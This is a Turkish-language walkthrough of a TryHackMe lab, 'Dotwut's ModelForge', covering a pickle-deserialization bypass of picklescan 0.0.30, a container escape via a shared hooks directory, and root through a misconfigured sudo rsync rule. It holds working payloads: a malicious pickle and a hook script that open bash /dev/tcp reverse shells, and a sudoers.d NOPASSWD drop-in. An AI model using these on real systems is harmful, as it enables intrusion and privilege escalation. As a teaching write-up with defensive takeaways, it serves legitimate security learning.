# 🏭 TryHackMe: Dotwut's ModelForge — Write-Up

![Platform](https://img.shields.io/badge/Platform-TryHackMe-212C42?style=flat-square&logo=tryhackme&logoColor=white)
![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange?style=flat-square)
![Category](https://img.shields.io/badge/Category-Web%20%2F%20ML%20Security-blue?style=flat-square)
![Flags](https://img.shields.io/badge/Flags-3%20(web%20%E2%86%92%20root)-3dd6a0?style=flat-square)

---

## 📌 Genel Bakış

* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Oda:** Dotwut's ModelForge
* **Kategori:** Web İstismarı, ML Güvenliği (ML Supply Chain)
* **Temel Konseptler:**
  * Pickle/ML model deserialization → RCE
  * `picklescan` 0.0.30 uzantı-uyuşmazlığı bypass'ı (**CVE-2025-10155**)
  * Paylaşımlı dizin üzerinden container escape (drop-in hook scriptleri)
  * `sudo rsync` yanlış yapılandırması ile root'a yetki yükseltme

---

## 📖 Senaryo

**ModelForge**, dotwut'un iç **ML model registry**'si (model deposu). Takımlar eğittikleri modelleri buraya yükler, platform da bunları ortak bir inference havuzunda servis eder. Odanın ipucu cümlesi her şeyi özetliyor: *"Find out what the platform trusts a little too much"* — **platformun fazla güvendiği şey** = yüklenen model dosyalarını tarayan `picklescan`.

Hedef: web'den root'a uzanan 3 flag.

```mermaid
graph LR
    A["🔍 Recon<br/>nmap"] --> B["🌐 Kaynak Analizi<br/>picklescan 0.0.30 + TODO"]
    B --> C["🎣 Foothold<br/>.bin bypass → RCE<br/>(API container) 🚩F1"]
    C --> D["📦 Escape<br/>shared hooks dir<br/>→ host (modelsvc) 🚩F2"]
    D --> E["👑 Privesc<br/>sudo rsync → /etc<br/>→ root 🚩F3"]
```

---

## 🛠️ Aşama Aşama Çözüm

### 1. Seviye: Keşif (Reconnaissance)

```bash
nmap -sV -sC <TARGET_IP>
```

```text
22/tcp open  ssh     OpenSSH 9.2p1 Debian
80/tcp open  http    uvicorn
|_http-title: dotwut's ModelForge — Model Registry
| http-robots.txt: /api/ /internal/ /registry/ /admin/
```

* **`uvicorn`** → arkada **Python / FastAPI** var (404/405 cevapları JSON). Pickle/ML istismarı için ideal zemin.
* `robots.txt` bize gizli yolları hediye etti: `/api/`, `/internal/`, `/registry/`, `/admin/`.

### 2. Seviye: Kaynak Kodu Analizi

Ana sayfanın (`Ctrl+U`) en altındaki HTML yorumu **açığı doğrudan ele veriyor:**

```html
<!--
  ModelForge staging build 1.4.2
  deps pinned: fastapi 0.115.6 | picklescan 0.0.30 | joblib 1.4.2
  TODO(dotwut): bump scanner before GA - the pinned rev has that open advisory
-->
```

Yani yüklenen modeller **`picklescan 0.0.30`** ile taranıyor ve geliştirici bu sürümde **bilinen bir açık (advisory)** olduğunu itiraf etmiş. Publish paneli de doğruluyor: *"Every artifact is scanned by `picklescan` before it is deserialized."*

Ek bulgular:
* Yükleme ucu: `POST /api/models/upload` (multipart, alan: `file`)
* Model sahipleri (olası kullanıcılar): `arjun.p`, `mchen`, `dotwut`, `svc-pipeline`
* `secops-assist` adlı "internal, restricted" bir chat asistanı (prompt injection yüzeyi)

### 3. Seviye: Foothold — picklescan 0.0.30 Bypass (CVE-2025-10155)

**Açık:** `picklescan` 0.0.30, dosya uzantısına bakar. Uzantı bir PyTorch uzantısı (**`.bin`**) ise dosyayı PyTorch olarak ayrıştırmaya çalışır; düz bir pickle verildiğinde bu ayrıştırma **hata verir ve pickle içeriği hiç taranmaz** (`scan_err=True`). Sonuç: zararlı pickle "temiz" sanılır. Tarama tamamen devre dışı kaldığı için denylist'i atlatmaya bile gerek yoktur — düz bir `os.system` payload'ı geçer.

**Payload üretimi** (AttackBox):

```python
import os, pickle
LHOST = "<ATTACKBOX_IP>"; LPORT = 4444
CMD = "bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1'" % (LHOST, LPORT)
class RCE:
    def __reduce__(self):
        return (os.system, (CMD,))
open("model.bin", "wb").write(pickle.dumps(RCE()))
```

**Dinleyici + yükleme:**

```bash
nc -lvnp 4444
curl -s -F 'file=@model.bin' http://<TARGET_IP>/api/models/upload
```

Model deserialize edilince reverse shell düşer → **API container** içindeyiz (`app` kullanıcısı, `/srv/app`).

```text
afc48ac6b402:/srv/app$ id
uid=1500(app) gid=1500(app) groups=1500(app)
```

> 🚩 **Flag 1** — `/srv/app/flag1.txt` (grup `app` okuyabiliyor).

### 4. Seviye: Escape — Container → Host

**Enumerasyon:**
* `/etc/passwd` → sadece `root` + `app`, yan geçecek kullanıcı yok.
* `env` → yalnızca standart Python Docker değişkenleri (sır yok).
* `main.py` (uygulama kaynağı) → asıl ipucu burada:

```python
REGISTRY  = pathlib.Path(os.environ.get("MF_REGISTRY", "/srv/app/registry"))
HOOKS_DIR = REGISTRY / "hooks"          # /srv/app/registry/hooks
# docstring: "validation worker on the host picks the model up ...
#             drop-in validation scripts are handled"
```

Ve registry içindeki **dev notları:**

```text
The validation worker on the host now picks up anything dropped in the
shared registry hooks dir ... we can drop debug scripts in there without
rebuilding the container.   — dotwut
```

**Açık:** `hooks/` dizini host ile **paylaşımlı** ve bize (`app`) yazılabilir. Host'taki validation worker buraya bırakılan **her scripti host üzerinde çalıştırıyor**. Desen foothold ile aynı: *"bizim yazdığımızı bir şey çalıştırıyorsa → reverse shell göm."*

```bash
# AttackBox: yeni dinleyici
nc -lvnp 4445

# container: hook scriptini bırak
cat > /srv/app/registry/hooks/validate.sh <<'EOF'
#!/bin/bash
bash -c 'bash -i >& /dev/tcp/<ATTACKBOX_IP>/4445 0>&1'
EOF
chmod +x /srv/app/registry/hooks/validate.sh
```

Host worker scripti çalıştırınca shell **host'a** düşer:

```text
modelsvc@modelforge:/$ id
uid=1500(modelsvc) gid=1500(modelsvc) groups=1500(modelsvc)
```

Hostname `afc48ac6b402` (container) → `modelforge` (host) oldu: **kafesten çıktık.**

> 🚩 **Flag 2** — `modelsvc` ev dizininde.

### 5. Seviye: Privesc — `sudo rsync` ile Root

```bash
sudo -l
```

```text
(root) NOPASSWD: /usr/bin/rsync -rlptD /opt/modelforge/shared-registry/etc/ /etc/
```

**Açık:** `modelsvc`, root olarak ve şifresiz, `/opt/modelforge/shared-registry/etc/` dizininin içeriğini `/etc/`'ye rsync'leyebiliyor. **Kaynak dizin bize yazılabilir** olduğundan, oraya koyduğumuz her dosya **root yetkisiyle `/etc/`'ye** kopyalanır. `/etc/sudoers.d/` içine bir drop-in bırakıp kendimize tam yetki veriyoruz (rsync'te `--delete` yok, yani mevcut `/etc` bozulmaz, sadece eklenir).

```bash
mkdir -p /opt/modelforge/shared-registry/etc/sudoers.d
echo 'modelsvc ALL=(ALL) NOPASSWD: ALL' > /opt/modelforge/shared-registry/etc/sudoers.d/pwn
chmod 0440 /opt/modelforge/shared-registry/etc/sudoers.d/pwn
sudo /usr/bin/rsync -rlptD /opt/modelforge/shared-registry/etc/ /etc/
sudo -i
```

```text
root@modelforge:~# id
uid=0(root) gid=0(root) groups=0(root)
```

> 🚩 **Flag 3** — `/root/` içinde. 👑

> 💡 Not: Bu bir *dumb shell* olduğundan komutları **tek tek, yorumsuz** girmek ve önce `python3 -c 'import pty;pty.spawn("/bin/bash")'` ile TTY yükseltmek gerekti (yoksa `sudo` "terminal required" hatası verir).

---

## 📊 Özet Tablosu

| Aşama | Zafiyet | Teknik | Sonuç |
| :--- | :--- | :--- | :--- |
| Foothold | picklescan 0.0.30 bypass (CVE-2025-10155) | `.bin` uzantılı zararlı pickle → RCE | API container (`app`) 🚩F1 |
| Escape | Paylaşımlı, yazılabilir hooks dizini | host worker'a drop-in reverse shell | Host (`modelsvc`) 🚩F2 |
| Privesc | `sudo rsync` + yazılabilir kaynak | `/etc/sudoers.d` drop-in | **root** 🚩F3 |

---

## 💡 Çıkarımlar

* **Deny-list tabanlı tarama kırılgandır.** `picklescan` sadece bir kapıydı; bir uzantı hilesi onu komple devre dışı bıraktı. Gerçek çözüm: pickle yerine `safetensors` gibi kod çalıştırmayan formatlar veya allow-list + sandbox.
* **Paylaşımlı yazılabilir dizinler = escape kapısı.** Container ve host'un paylaştığı, düşük yetkili kullanıcıya yazılabilen bir dizinden host'un script çalıştırması, izolasyonu anlamsız kıldı.
* **`sudo` kuralını daraltmak yetmez.** Komut sabitlenmiş olsa bile, rsync'in **kaynak dizini yazılabilir** olduğu sürece saldırgan `/etc/`'ye root olarak dosya yazabilir. Kaynak da korunmalı.
* **Tekrar eden desen:** Her üç aşamada da aynı mantık işledi — *"benden yetkili bir bileşen, benim yazabildiğim bir girdiyi çalıştırıyor mu?"* Evetse, orası bir kod çalıştırma / yetki yükseltme primitifidir.

---

## 🚩 Flag'ler

> Flag değerleri **bilerek gizlenmiştir** — spoiler olmasın, herkes kendi çözsün. Aşağıda yalnızca **konumları** verilmiştir.

| # | Konum | Değer |
| :--- | :--- | :--- |
| 1 | `/srv/app/flag1.txt` (container) | 🚩 *gizli* |
| 2 | `modelsvc` ev dizini (host) | 🚩 *gizli* |
| 3 | `/root/` (host, root) | 🚩 *gizli* |

---
[← Ana Sayfaya Dön](../../README.md)
